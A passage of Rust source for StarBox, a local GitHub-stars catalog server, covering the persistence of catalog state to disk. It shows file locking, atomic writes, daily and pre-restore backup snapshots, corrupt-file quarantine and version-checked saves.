// StarBox — your GitHub stars, organized into a catalog by purpose.
//
// One native binary, no Electron, no account, no telemetry.
// The Rust server fetches + enriches repos from the GitHub API,
// auto-categorizes them (AI, Emulation, Dev Tools, ...), and serves
// an embedded catalog UI. Your token (if you give one) is only ever
// forwarded to api.github.com and stored in your browser's localStorage.

use serde::Serialize;
use serde_json::{json, Value};
use std::collections::HashMap;
use std::io::Read;
use std::collections::HashSet;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Condvar, Mutex, OnceLock};
use std::time::{Duration, Instant};
use tiny_http::{Header, Method, Response, Server, StatusCode};

// The UI is embedded at compile time — the shipped binary is fully self-contained.
const INDEX_HTML: &str = include_str!("../static/index.html.tmpl");
const LOGO_SVG: &str = include_str!("../static/starbox.svg");
const CACHE_TTL: Duration = Duration::from_secs(3600);
const MAX_STARRED_PAGES: u32 = 40; // 100/page -> up to 4,000 starred repos
const STARRED_PAGE_BATCH: u32 = 4; // pages per parallel burst; small batches keep GitHub limits happy
const MAX_LIST_REPOS: usize = 500;
const MAX_CACHE_ENTRIES: usize = 512;
const MAX_CACHE_BYTES: usize = 32 * 1024 * 1024;
const MAX_ETAG_ENTRIES: usize = 2000;
const MAX_ETAG_BYTES: usize = 32 * 1024 * 1024;
const MAX_ETAG_FILE_BYTES: u64 = 48 * 1024 * 1024;
const CALL_TIMEOUT: Duration = Duration::from_secs(30);
const REQUEST_BUDGET: Duration = Duration::from_secs(120);
const DEADLINE_MSG: &str = "Stopped after 2 minutes — run it again to continue.";
const MAX_HANDLERS: usize = 32;
static ACTIVE_HANDLERS: AtomicUsize = AtomicUsize::new(0);
// Repository the Updates dialog reads releases from, and the longest release
// notes excerpt it passes to the UI.
const UPDATE_REPO: &str = "Rxngo/starbox";
const UPDATE_NOTES_MAX: usize = 6000;

struct CacheEntry { at: Instant, used: Instant, value: Arc<Value>, size: usize }
type Cache = Arc<Mutex<HashMap<String, CacheEntry>>>;

/// Approximate serialized JSON size, used for cache byte budgets.
fn json_size(v: &Value) -> usize {
    match v {
        Value::Null | Value::Bool(_) => 4,
        Value::Number(n) => n.to_string().len(),
        Value::String(s) => s.len() + 2,
        Value::Array(a) => 2 + a.iter().map(|x| json_size(x) + 1).sum::<usize>(),
        Value::Object(o) => 2 + o.iter().map(|(k, x)| k.len() + 4 + json_size(x)).sum::<usize>(),
    }
}

#[derive(Serialize, Clone)]
struct Repo {
    id: u64,
    full_name: String,
    name: String,
    owner: String,
    avatar_url: String,
    description: String,
    html_url: String,
    homepage: String,
    stars: u64,
    forks: u64,
    open_issues: u64,
    language: String,
    topics: Vec<String>,
    license: String,
    updated_at: String,
    pushed_at: String,
    created_at: String,
    starred_at: Option<String>,
    archived: bool,
    fork: bool,
    category: String,
    /// Runner-up category when the auto-categorization was close
    /// (empty = confident). Powers the "near X" badge + is:uncertain.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    near_category: String,
}

/// Where persistent state lives: $STARBOX_DATA_DIR, else ~/.starbox.
/// Holds catalog + notes/tags/status/overrides so they survive browser
/// clears and follow you between machines. The GitHub token is never
/// stored here — it stays in the browser.
fn data_dir() -> std::path::PathBuf {
    if let Ok(d) = std::env::var("STARBOX_DATA_DIR") {
        if !d.trim().is_empty() {
            return std::path::PathBuf::from(d);
        }
    }
    let home = std::env::var("HOME")
        .or_else(|_| std::env::var("USERPROFILE"))
        .unwrap_or_else(|_| ".".into());
    std::path::PathBuf::from(home).join(".starbox")
}

fn state_path() -> std::path::PathBuf {
    data_dir().join("state.json")
}

// Lock a stable sibling: state.json itself is replaced on every commit.
// Independent servers and CLI restores all hold this handle until the
// version check, snapshots, backup, rename and cache update are complete.
fn lock_state(dir: &std::path::Path) -> Result<std::fs::File, (u16, String)> {
    let mut dirs = std::fs::DirBuilder::new();
    let mut opts = std::fs::OpenOptions::new();
    #[cfg(unix)]
    {
        use std::os::unix::fs::{DirBuilderExt, OpenOptionsExt};
        dirs.mode(0o700);
        opts.mode(0o600);
    }
    dirs.recursive(true).create(dir)
        .map_err(|e| (500, format!("Could not create {}: {e}", dir.display())))?;
    let file = opts.read(true).write(true).create(true).truncate(false)
        .open(dir.join("state.lock"))
        .map_err(|e| (500, format!("Could not open catalog lock: {e}")))?;
    file.lock().map_err(|e| (500, format!("Could not lock catalog: {e}")))?;
    Ok(file)
}

fn parse_state_object(text: &str) -> Option<Value> {
    match serde_json::from_str::<Value>(text) {
        Ok(v @ Value::Object(_)) => Some(v),
        _ => None, // non-object JSON is corrupt state, not a catalog
    }
}

// The only state keys that persist. Restore-point snapshots use the same
// allowlist, so tokens, compare-and-swap bases and unknown fields never enter
// a backup file.
const STATE_KNOWN_KEYS: &[&str] = &[
    "repos", "source", "overrides", "personal", "customCats", "inbox",
    "collections", "username", "list", "lastLoad", "sourceKind", "schema_version",
];

const BACKUPS_DIR: &str = "backups";
const MAX_BACKUPS: usize = 14;
const MAX_BACKUP_BYTES: u64 = 64 * 1024 * 1024;

fn validate_state_fields(obj: &serde_json::Map<String, Value>) -> Result<(), String> {
    for k in ["source", "sourceKind", "username", "list"] {
        if obj.get(k).is_some_and(|v| !v.is_string()) {
            return Err(format!("State {k} must be text."));
        }
    }
    if let Some(r) = obj.get("repos") {
        if !r.is_array() { return Err("State repos must be an array.".into()); }
    }
    for k in ["overrides", "personal", "inbox"] {
        if let Some(v) = obj.get(k) {
            if !v.is_object() { return Err(format!("State {k} must be an object.")); }
        }
    }
    for k in ["customCats", "collections"] {
        if let Some(v) = obj.get(k) {
            if !v.is_array() { return Err(format!("State {k} must be an array.")); }
        }
    }
    Ok(())
}

fn sanitize_state(prev: &Value) -> Option<Value> {
    let obj = prev.as_object()?;
    let mut out = serde_json::Map::new();
    for k in STATE_KNOWN_KEYS {
        if let Some(v) = obj.get(*k) {
            out.insert((*k).to_string(), v.clone());
        }
    }
    Some(Value::Object(out))
}

fn good_state_value(prev: &Value) -> Option<Value> {
    let obj = prev.as_object()?;
    validate_state_fields(obj).ok()?;
    let out = sanitize_state(prev)?;
    if out.as_object()?.is_empty() { return None; }
    Some(out)
}

// A state file worth protecting with a snapshot: an object with sane field
// types and at least one known state key.
fn parse_good_state(text: &str) -> Option<Value> {
    let parsed = parse_state_object(text)?;
    let obj = parsed.as_object()?;
    validate_state_fields(obj).ok()?;
    if !STATE_KNOWN_KEYS.iter().any(|k| obj.contains_key(*k)) { return None; }
    Some(parsed)
}

fn parse_backup_state(text: &str) -> Option<Value> {
    let parsed = parse_good_state(text)?;
    sanitize_state(&parsed)
}

fn epoch_ms() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis() as u64).unwrap_or(0)
}

// Convert Unix days to a proleptic Gregorian (year, month, day).
fn civil_from_days(z: i64) -> (i64, u32, u32) {
    let z = z + 719468;
    let era = if z >= 0 { z } else { z - 146096 } / 146097;
    let doe = (z - era * 146097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let m = (if mp < 10 { mp + 3 } else { mp - 9 }) as u32;
    (if m <= 2 { y + 1 } else { y }, m, d)
}

fn utc_parts(ms: u64) -> (i64, u32, u32, u32, u32, u32, u32) {
    let secs = (ms / 1000) as i64;
    let days = secs.div_euclid(86400);
    let rem = secs.rem_euclid(86400) as u32;
    let (y, m, d) = civil_from_days(days);
    (y, m, d, rem / 3600, (rem % 3600) / 60, rem % 60, (ms % 1000) as u32)
}

fn daily_backup_name(ms: u64) -> String {
    let (y, m, d, ..) = utc_parts(ms);
    format!("state-{y:04}-{m:02}-{d:02}.json")
}

fn pre_restore_backup_name(ms: u64) -> String {
    let (y, m, d, h, mi, s, milli) = utc_parts(ms);
    format!("state-{y:04}-{m:02}-{d:02}T{h:02}-{mi:02}-{s:02}-{milli:03}Z.json")
}

fn digits(s: &str) -> bool {
    !s.is_empty() && s.bytes().all(|b| b.is_ascii_digit())
}

fn days_in_month(y: i64, m: u32) -> u32 {
    match m {
        1 | 3 | 5 | 7 | 8 | 10 | 12 => 31,
        4 | 6 | 9 | 11 => 30,
        2 => if (y % 4 == 0 && y % 100 != 0) || y % 400 == 0 { 29 } else { 28 },
        _ => 0,
    }
}

fn valid_date_text(s: &str) -> bool {
    if s.len() != 10 || !s.is_ascii() { return false; }
    let b = s.as_bytes();
    if b[4] != b'-' || b[7] != b'-' { return false; }
    if !digits(&s[0..4]) || !digits(&s[5..7]) || !digits(&s[8..10]) { return false; }
    let y: i64 = s[0..4].parse().unwrap_or(0);
    let m: u32 = s[5..7].parse().unwrap_or(0);
    let d: u32 = s[8..10].parse().unwrap_or(0);
    (1..=12).contains(&m) && d >= 1 && d <= days_in_month(y, m)
}

fn valid_backup_name(name: &str) -> bool {
    let Some(mid) = name.strip_prefix("state-").and_then(|s| s.strip_suffix(".json")) else {
        return false;
    };
    if mid.len() == 10 { return valid_date_text(mid); }
    if mid.len() != 24 || !mid.is_ascii() { return false; }
    let b = mid.as_bytes();
    if b[10] != b'T' || b[13] != b'-' || b[16] != b'-' || b[19] != b'-' || b[23] != b'Z' {
        return false;
    }
    if !valid_date_text(&mid[0..10]) { return false; }
    for (a, z) in [(11, 13), (14, 16), (17, 19), (20, 23)] {
        if !digits(&mid[a..z]) { return false; }
    }
    let h: u32 = mid[11..13].parse().unwrap_or(99);
    let mi: u32 = mid[14..16].parse().unwrap_or(99);
    let sec: u32 = mid[17..19].parse().unwrap_or(99);
    let milli: u32 = mid[20..23].parse().unwrap_or(999);
    h <= 23 && mi <= 59 && sec <= 59 && milli <= 999
}

fn backup_label(name: &str) -> String {
    let Some(mid) = name.strip_prefix("state-").and_then(|s| s.strip_suffix(".json")) else {
        return name.to_string();
    };
    if mid.len() == 10 { return mid.to_string(); }
    if mid.len() == 24 && mid.is_ascii() {
        return format!("{} {}:{} UTC", &mid[0..10], &mid[11..13], &mid[14..16]);
    }
    name.to_string()
}

fn human_size(bytes: u64) -> String {
    if bytes < 1024 { format!("{bytes} B") }
    else if bytes < 1024 * 1024 { format!("{:.1} KB", bytes as f64 / 1024.0) }
    else { format!("{:.1} MB", bytes as f64 / (1024.0 * 1024.0)) }
}

fn ensure_backups_dir(dir: &std::path::Path) -> std::io::Result<std::path::PathBuf> {
    let bdir = dir.join(BACKUPS_DIR);
    std::fs::create_dir_all(&bdir)?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = std::fs::set_permissions(&bdir, std::fs::Permissions::from_mode(0o700));
    }
    Ok(bdir)
}

struct BackupFile { name: String, size: u64 }

fn backup_files(bdir: &std::path::Path) -> Vec<BackupFile> {
    let Ok(rd) = std::fs::read_dir(bdir) else { return Vec::new(); };
    let mut out = Vec::new();
    for entry in rd.flatten() {
        let Ok(ft) = entry.file_type() else { continue; };
        if !ft.is_file() { continue; } // snapshots are regular files, not symlinks
        let name = entry.file_name().to_string_lossy().into_owned();
        if !valid_backup_name(&name) { continue; }
        let Ok(meta) = entry.metadata() else { continue; };
        out.push(BackupFile { name, size: meta.len() });
    }
    // Names include UTC date/time, so descending name order is newest first.
    out.sort_by(|a, b| b.name.cmp(&a.name));
    out
}

fn prune_backups_in(bdir: &std::path::Path, max_files: usize, max_bytes: u64) {
    let mut kept = 0usize;
    let mut bytes = 0u64;
    for f in backup_files(bdir) {
        let fits = kept < max_files && bytes.saturating_add(f.size) <= max_bytes;
        if fits {
            kept += 1;
            bytes += f.size;
        } else {
            let _ = std::fs::remove_file(bdir.join(&f.name));
        }
    }
}

fn prune_backups(bdir: &std::path::Path) {
    prune_backups_in(bdir, MAX_BACKUPS, MAX_BACKUP_BYTES);
}

fn write_snapshot_text(bdir: &std::path::Path, name: &str, text: &str, max_bytes: u64)
    -> std::io::Result<()>
{
    if text.len() as u64 > max_bytes {
        return Err(std::io::Error::new(std::io::ErrorKind::InvalidData,
            "state is larger than the 64 MB restore-point limit"));
    }
    write_file_atomic(bdir, name, text)?;
    prune_backups(bdir);
    Ok(())
}

fn write_snapshot_file(bdir: &std::path::Path, name: &str, snap: &Value)
    -> std::io::Result<()>
{
    write_snapshot_text(bdir, name, &snap.to_string(), MAX_BACKUP_BYTES)
}

fn snapshot_daily_if_needed(dir: &std::path::Path, prev: &Value, now_ms: u64)
    -> std::io::Result<Option<String>>
{
    let bdir = ensure_backups_dir(dir)?;
    let name = daily_backup_name(now_ms);
    // One daily copy per UTC day: any earlier snapshot from today (including a
    // pre-restore copy) means today's daily slot was already taken, even if
    // pruning has since evicted the daily file itself.
    let day_base = name.strip_suffix(".json").unwrap_or(&name);
    let pre_prefix = format!("{day_base}T");
    if backup_files(&bdir).iter().any(|f| f.name == name || f.name.starts_with(&pre_prefix)) {
        return Ok(None);
    }
    let snap = good_state_value(prev).ok_or_else(|| std::io::Error::new(
        std::io::ErrorKind::InvalidData, "state is not a valid StarBox state"))?;
    write_snapshot_file(&bdir, &name, &snap)?;
    if !bdir.join(&name).is_file() { return Ok(None); } // evicted (clock moved back)
    Ok(Some(name))
}

fn write_pre_restore_snapshot(dir: &std::path::Path, prev: &Value, now_ms: u64)
    -> std::io::Result<String>
{
    let bdir = ensure_backups_dir(dir)?;
    let snap = good_state_value(prev).ok_or_else(|| std::io::Error::new(
        std::io::ErrorKind::InvalidData, "state is not a valid StarBox state"))?;
    let mut ms = now_ms;
    let name = loop {
        let candidate = pre_restore_backup_name(ms);
        if !bdir.join(&candidate).exists() { break candidate; }
        ms = ms.saturating_add(1);
    };
    write_snapshot_file(&bdir, &name, &snap)?;
    if !bdir.join(&name).is_file() {
        return Err(std::io::Error::new(std::io::ErrorKind::Other,
            "the restore-point budget could not keep the new copy"));
    }
    Ok(name)
}

struct BackupInfo { name: String, created_at: u64, size: u64, projects: usize }

fn list_backup_infos(dir: &std::path::Path) -> Vec<BackupInfo> {
    let bdir = dir.join(BACKUPS_DIR);
    let mut out = Vec::new();
    for f in backup_files(&bdir) {
        if f.size > MAX_BACKUP_BYTES { continue; }
        let path = bdir.join(&f.name);
        let Ok(meta) = std::fs::metadata(&path) else { continue; };
        let Ok(text) = std::fs::read_to_string(&path) else { continue; };
        let Some(state) = parse_backup_state(&text) else { continue; };
        let projects = state.get("repos").and_then(|v| v.as_array())
            .map(|a| a.len()).unwrap_or(0);
        let created_at = meta.modified().ok()
            .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
            .map(|d| d.as_millis() as u64).unwrap_or(0);
        out.push(BackupInfo { name: f.name, created_at, size: f.size, projects });
    }
    out
}

fn backup_json(info: &BackupInfo) -> Value {
    json!({"name": info.name, "created_at": info.created_at,
        "size": info.size, "projects": info.projects})
}

fn list_backups_in(dir: &std::path::Path) -> Value {
    json!({"backups": list_backup_infos(dir).iter().map(backup_json).collect::<Vec<_>>()})
}

fn list_backups() -> Value {
    list_backups_in(&data_dir())
}

fn restore_backup_in(dir: &std::path::Path, name: &str, expected_version: Option<u64>)
    -> Result<Value, (u16, String)>
{
    if !valid_backup_name(name) {
        return Err((400, "Invalid restore point name.".into()));
    }
    let bdir = dir.join(BACKUPS_DIR);
    let path = bdir.join(name);
    let meta = match std::fs::symlink_metadata(&path) {
        Ok(m) => m,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            return Err((404, "Restore point not found.".into()));
        }
        Err(e) => return Err((500, format!("Could not read restore point: {e}"))),
    };
    if !meta.file_type().is_file() {
        return Err((400, "Restore point is not a regular file.".into()));
    }
    if meta.len() > MAX_BACKUP_BYTES {
        return Err((400, "Restore point is too large.".into()));
    }
    let text = std::fs::read_to_string(&path)
        .map_err(|_| (400, "Restore point is not valid StarBox state.".to_string()))?;
    let restored = parse_backup_state(&text)
        .ok_or_else(|| (400, "Restore point is not valid StarBox state.".to_string()))?;
    let now_ms = epoch_ms();
    let _guard = lock_state(dir)?;
    let state_file = dir.join("state.json");
    let existing = match std::fs::read_to_string(&state_file) {
        Ok(text) => Some(text),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
        // Invalid UTF-8 counts as corrupt: restore still replaces it, and the
        // existing .bak is kept instead of being overwritten with garbage.
        Err(e) if e.kind() == std::io::ErrorKind::InvalidData => None,
        Err(e) => return Err((500, format!("Could not read saved state: {e}"))),
    };
    // Version numbers still bump above any readable primary, but only a
    // shape-valid state is copied into snapshots or promoted to .bak.
    let existing_parsed = existing.as_deref().and_then(parse_state_object);
    let existing_version = existing_parsed.as_ref().and_then(state_version).unwrap_or(0);
    // A different process might have saved between the browser's final
    // flush and this restore. Check again while holding the file lock.
    if expected_version.is_some_and(|v| v != existing_version) {
        return Err((409, "The catalog changed before restoring. Review the latest copy and retry.".into()));
    }
    let existing_valid = existing.as_deref().and_then(parse_good_state);
    let backup_text = std::fs::read_to_string(dir.join("state.json.bak")).ok();
    let backup_valid = backup_text.as_deref().and_then(parse_good_state);
    let backup_version = backup_valid.as_ref().and_then(state_version).unwrap_or(0);
    // Save the current good state first. If the primary is corrupt or missing,
    // the last good .bak is the best current state there is.
    let current_good = existing_valid.as_ref().or(backup_valid.as_ref());
    if let Some(prev) = current_good {
        // A restore is a state write too: if it is the first write of the UTC
        // day, take the daily snapshot before the extra pre-restore copy.
        if let Err(e) = snapshot_daily_if_needed(dir, prev, now_ms) {
            eprintln!("Warning: could not save daily restore point: {e}");
        }
    }
    let pre_restore = match current_good {
        Some(prev) => Some(write_pre_restore_snapshot(dir, prev, now_ms)
            .map_err(|e| (500, format!("Could not save the current state before restoring: {e}")))?),
        None => None,
    };
    let new_updated = now_ms.max(existing_version.saturating_add(1))
        .max(backup_version.saturating_add(1));
    let mut restored = restored;
    if let Some(obj) = restored.as_object_mut() {
        obj.insert("updated_at".into(), json!(new_updated));
        obj.entry("schema_version").or_insert(json!(1));
    }
    // Keep .bak: the valid previous primary becomes .bak like a normal save.
    // A corrupt, malformed or missing primary never overwrites the last good .bak.
    let bak_to_write = if existing_valid.is_some() { existing.as_deref() } else { None };
    commit_state_in(dir, &restored.to_string(), bak_to_write, new_updated)?;
    let projects = restored.get("repos").and_then(|v| v.as_array())
        .map(|a| a.len()).unwrap_or(0);
    Ok(json!({"ok": true, "restored": name, "updated_at": new_updated,
        "projects": projects, "pre_restore": pre_restore}))
}

fn restore_backup(body: &str) -> Result<Value, (u16, String)> {
    let parsed: Value = serde_json::from_str(body)
        .map_err(|_| (400, "Send JSON like {\"name\": \"state-YYYY-MM-DD.json\"}".to_string()))?;
    let name = parsed.get("name").and_then(|v| v.as_str()).unwrap_or("");
    let expected = parsed.get("base_updated_at").map(|v| value_version(v)
        .ok_or((400, "Invalid catalog version.".to_string()))).transpose()?;
    restore_backup_in(&data_dir(), name, expected)
}

// Stored version numbers are millisecond timestamps. The write guard and the
// HTTP GET both treat a missing, non-integer or JS-unsafe value as version 0
// so the browser and the server always agree on the version on disk.
fn value_version(v: &Value) -> Option<u64> {
    v.as_u64().filter(|n| *n <= (1u64 << 53) - 1)
}

fn state_version(obj: &Value) -> Option<u64> {
    obj.get("updated_at").and_then(value_version)
}

// Atomic file write (temp file + fsync + rename + dir fsync), 0600.
fn write_file_atomic(dir: &std::path::Path, name: &str, text: &str) -> std::io::Result<()> {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos()).unwrap_or(0);
    let tmp = dir.join(format!("{name}.tmp-{}-{nanos}", std::process::id()));
    let result: std::io::Result<()> = (|| {
        use std::io::Write;
        let mut opts = std::fs::OpenOptions::new();
        opts.write(true).create(true).truncate(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            opts.mode(0o600);
        }
        let mut f = opts.open(&tmp)?;
        f.write_all(text.as_bytes())?;
        f.sync_all()?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let _ = std::fs::set_permissions(&tmp, std::fs::Permissions::from_mode(0o600));
        }
        std::fs::rename(&tmp, dir.join(name))?;
        #[cfg(unix)]
        std::fs::File::open(dir)?.sync_all()?;
        Ok(())
    })();
    if result.is_err() { let _ = std::fs::remove_file(&tmp); }
    result
}

fn write_state_atomic(dir: &std::path::Path, text: &str) -> std::io::Result<()> {
    write_file_atomic(dir, "state.json", text)
}

// Shared state commit: private data dir, optional previous-good .bak, atomic
// primary write, and version-cache priming. Both normal saves and restores go
// through this path so they cannot drift.
fn commit_state_in(dir: &std::path::Path, text: &str, bak_text: Option<&str>,
    new_updated: u64) -> Result<(), (u16, String)>
{
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = std::fs::set_permissions(dir, std::fs::Permissions::from_mode(0o700));
    }
    // Keep the previous good copy as .bak, 0600 and written atomically so a
    // crash cannot destroy the only backup.
    if let Some(prev) = bak_text {
        write_file_atomic(dir, "state.json.bak", prev)
            .map_err(|e| (500, format!("Could not back up the current catalog: {e}")))?;
    }
    write_state_atomic(dir, text)
        .map_err(|e| (500, format!("Could not save state: {e}")))?;
    let state_file = dir.join("state.json");
    let written_stamp = std::fs::File::open(&state_file).ok()
        .and_then(|f| f.metadata().ok())
        .map(|m| StateStamp::of(&m));
    match written_stamp {
        Some(stamp) => cache_state_version(&state_file, stamp, new_updated),
        None => clear_state_version_cache(),
    }
    Ok(())
}

fn backup_state_in(dir: &std::path::Path) -> Option<Value> {
    std::fs::read_to_string(dir.join("state.json.bak"))
        .ok()
        .and_then(|t| parse_good_state(&t))
}

fn quarantine_corrupt_state(dir: &std::path::Path) -> std::io::Result<()> {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos()).unwrap_or(0);
    // pid+nanos: two processes (or two corruptions in one second) must not
    // clobber each other's quarantined copy.
    let quarantine = dir.join(format!("state.json.corrupt-{}-{nanos}", std::process::id()));
    std::fs::rename(dir.join("state.json"), &quarantine)?;
    eprintln!("Warning: corrupt state.json moved to {}", quarantine.display());
    Ok(())
}

fn recover_quarantined_state(dir: &std::path::Path) -> Value {
    // Quarantine corrupt state instead of silently treating it as empty (the
    // next sync would overwrite whatever was in there), then recover the last
    // good backup if there is one.
    if let Err(e) = quarantine_corrupt_state(dir) {
        return json!({"error": format!("Could not quarantine damaged catalog: {e}")});
    }
    match backup_state_in(dir) {
        Some(mut v) => {
            if let Err(e) = write_state_atomic(dir, &v.to_string()) {
                return json!({"error": format!("Could not recover catalog backup: {e}")});
            }
            if let Some(obj) = v.as_object_mut() {
                obj.insert("recovered".into(), json!(true));
            }
            v
        }
        None => json!({"empty": true}),
    }
}

fn read_state() -> Value {
    let mut v = read_state_in(&data_dir());
    // Report the version number the write guard checks against.
    if v.get("updated_at").is_some() && state_version(&v).is_none() {
        if let Some(obj) = v.as_object_mut() {
            obj.insert("updated_at".into(), json!(0));
        }
    }
    v
}

// Extract only the top-level updated_at value for the warm-startup check.
// Unknown fields are validated and skipped without building the full state
// tree, so checking a large catalog stays cheap. Missing, corrupt or odd files
// report 0; the client then uses the full state GET, which can recover backups.
#[derive(serde::Deserialize)]
struct StateVersionDoc {
    #[serde(default)]
    updated_at: Option<Value>,
}

// The cache belongs to the file version actually read from this handle. Any
// write or external replacement changes the stamp, so a stale version is never
// returned; recovery paths clear the cache as well.
#[derive(Clone, Copy, PartialEq, Eq)]
struct StateStamp {
    len: u64,
    modified_ns: Option<u128>,
    #[cfg(unix)]
    dev: u64,
    #[cfg(unix)]
    ino: u64,
    #[cfg(unix)]
    ctime: i64,
    #[cfg(unix)]
    ctime_nsec: i64,
    #[cfg(unix)]
    mtime: i64,
    #[cfg(unix)]
    mtime_nsec: i64,
}

impl StateStamp {
    fn of(meta: &std::fs::Metadata) -> Self {
        let len = meta.len();
        let modified_ns = meta.modified().ok()
            .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
            .map(|d| d.as_nanos());
        #[cfg(unix)]
        {
            use std::os::unix::fs::MetadataExt;
            Self { len, modified_ns, dev: meta.dev(), ino: meta.ino(),
                ctime: meta.ctime(), ctime_nsec: meta.ctime_nsec(),
                mtime: meta.mtime(), mtime_nsec: meta.mtime_nsec() }
        }
        #[cfg(not(unix))]
        Self { len, modified_ns }
    }
}

struct StateVersionCache {
    path: std::path::PathBuf,
    stamp: StateStamp,
    version: u64,
}

static STATE_VERSION_CACHE: Mutex<Option<StateVersionCache>> = Mutex::new(None);
// Other platforms lack Unix file identity and change times, so skip the stamp
// cache there and re-read the small version field instead of risking a false hit.
const STATE_VERSION_CACHE_ENABLED: bool = cfg!(unix);

fn open_state_file(dir: &std::path::Path) -> (std::path::PathBuf, std::io::Result<std::fs::File>, Option<StateStamp>) {
    let path = dir.join("state.json");
    let file = std::fs::File::open(&path);
    let stamp = file.as_ref().ok()
        .and_then(|f| f.metadata().ok())
        .map(|m| StateStamp::of(&m));
    (path, file, stamp)
}

fn cache_state_version(path: &std::path::Path, stamp: StateStamp, version: u64) {
    if !STATE_VERSION_CACHE_ENABLED { return; }
    *STATE_VERSION_CACHE.lock().unwrap_or_else(|e| e.into_inner()) = Some(StateVersionCache {
        path: path.to_path_buf(), stamp, version,
    });
}

fn clear_state_version_cache() {
    *STATE_VERSION_CACHE.lock().unwrap_or_else(|e| e.into_inner()) = None;
}

fn read_state_version_in(dir: &std::path::Path) -> u64 {
    // The stamp and version come from the same open handle. Only the full
    // read below can change the file (during recovery).
    let (path, file, stamp) = open_state_file(dir);
    let Ok(file) = file else { return 0; };
    let Some(stamp) = stamp else { return 0; };
    if STATE_VERSION_CACHE_ENABLED {
        if let Some(c) = STATE_VERSION_CACHE.lock().unwrap_or_else(|e| e.into_inner()).as_ref() {
            if c.path == path && c.stamp == stamp { return c.version; }
        }
    }
    // On a cache miss (for example after a server restart) this scans the file
    // without building the full state tree; a full read or write primes the cache.
    let mut reader = std::io::BufReader::new(file);
    let Ok(doc) = serde_json::from_reader::<_, StateVersionDoc>(&mut reader) else { return 0; };
    let version = doc.updated_at.as_ref().and_then(value_version).unwrap_or(0);
    cache_state_version(&path, stamp, version);
    version
}

fn read_state_version() -> Value {
    json!({"updated_at": read_state_version_in(&data_dir())})
}

fn read_state_in(dir: &std::path::Path) -> Value {
    let _guard = match lock_state(dir) {
        Ok(file) => file,
        Err((_, msg)) => return json!({"error": msg}),
    };
    let (path, opened, stamp) = open_state_file(dir);
    let read = opened.and_then(|mut f| {
        let mut text = String::new();
        f.read_to_string(&mut text).map(|_| text)
    });
    match read {
        Ok(text) => match parse_good_state(&text) {
            Some(v) => {
                if let Some(stamp) = stamp {
                    cache_state_version(&path, stamp, state_version(&v).unwrap_or(0));
                }
                v
            }
            None => {
                clear_state_version_cache();
                recover_quarantined_state(dir)
            }
        },
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            clear_state_version_cache();
            json!({"empty": true})
        }
        // Invalid UTF-8 is corrupt state too: quarantine it and restore the
        // backup so later saves can succeed.
        Err(e) if e.kind() == std::io::ErrorKind::InvalidData => {
            clear_state_version_cache();
            recover_quarantined_state(dir)
        }
        // A read error is not "no state" — recover the backup, or say so,
        // or the UI would overwrite.
        Err(e) => {
            clear_state_version_cache();
            match backup_state_in(dir) {
                Some(mut v) => {
                    if let Some(obj) = v.as_object_mut() {
                        obj.insert("recovered".into(), json!(true));
                    }
                    v
                }
                None => json!({"error": format!("Could not read saved state: {e}")}),
            }
        },
    }
}

fn write_state(body: &str) -> Result<Value, (u16, String)> {
    write_state_in(body, &data_dir())
}

fn write_state_in(body: &str, dir: &std::path::Path) -> Result<Value, (u16, String)> {
    let mut parsed: Value = serde_json::from_str(body)
        .map_err(|_| (400, "State must be a JSON object.".to_string()))?;
    let incoming_base = {
        let obj = parsed.as_object_mut()
            .ok_or((400, "State must be a JSON object.".to_string()))?;
        obj.remove("token"); // never persist credentials server-side
        // Compare-and-swap base: the version of state.json the sender last
        // loaded. It is checked against the file under the lock, then dropped
        // (never persisted), so a browser copy that never saw the current
        // file (after an update, a data move, or another tab's save) cannot
        // overwrite it. The server assigns the stored version itself.
        let base = obj.remove("base_updated_at");
        // Shape validation: only known keys with sane types persist.
        obj.retain(|k, _| STATE_KNOWN_KEYS.contains(&k.as_str()));
        validate_state_fields(obj).map_err(|e| (400, e))?;
        obj.entry("schema_version").or_insert(json!(1));
        base
    };
    // Version guard, checked under the lock against the file itself so a
    // concurrent write cannot slip between the check and the rename.
    // state.json is authoritative: an existing state can only be replaced by
    // a sender that names the exact version it loaded, and the server then
    // assigns a strictly newer version. A missing or non-u64 stored version
    // counts as 0, the same value the HTTP GET reports. A corrupt or
    // unreadable primary is never overwritten here: the sender is told to
    // reload, and the GET path quarantines it and recovers the backup.
    let now_ms = epoch_ms();
    let _guard = lock_state(dir)?;
    let state_file = dir.join("state.json");
    let existing = match std::fs::read_to_string(&state_file) {
        Ok(text) => Some(text),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
        Err(e) if e.kind() == std::io::ErrorKind::InvalidData => return Err((409,
            "Saved state could not be read; reload to adopt it.".into())),
        Err(e) => return Err((500, format!("Could not read saved state: {e}"))),
    };
    let prev_state = existing.as_deref().map(parse_good_state);
    let new_updated = match prev_state.as_ref() {
        None => now_ms, // no saved state yet: the first write is accepted
        Some(None) => return Err((409,
            "Saved state could not be read; reload to adopt it.".into())),
        Some(Some(prev)) => {
            let stored = state_version(prev).unwrap_or(0);
            if incoming_base.as_ref().and_then(|v| v.as_u64()) != Some(stored) {
                return Err((409,
                    "Saved state changed since this copy was loaded; reload to adopt it.".into()));
            }
            now_ms.max(stored.saturating_add(1))
        }
    };
    // Daily snapshots are optional. The immediate .bak in commit_state_in
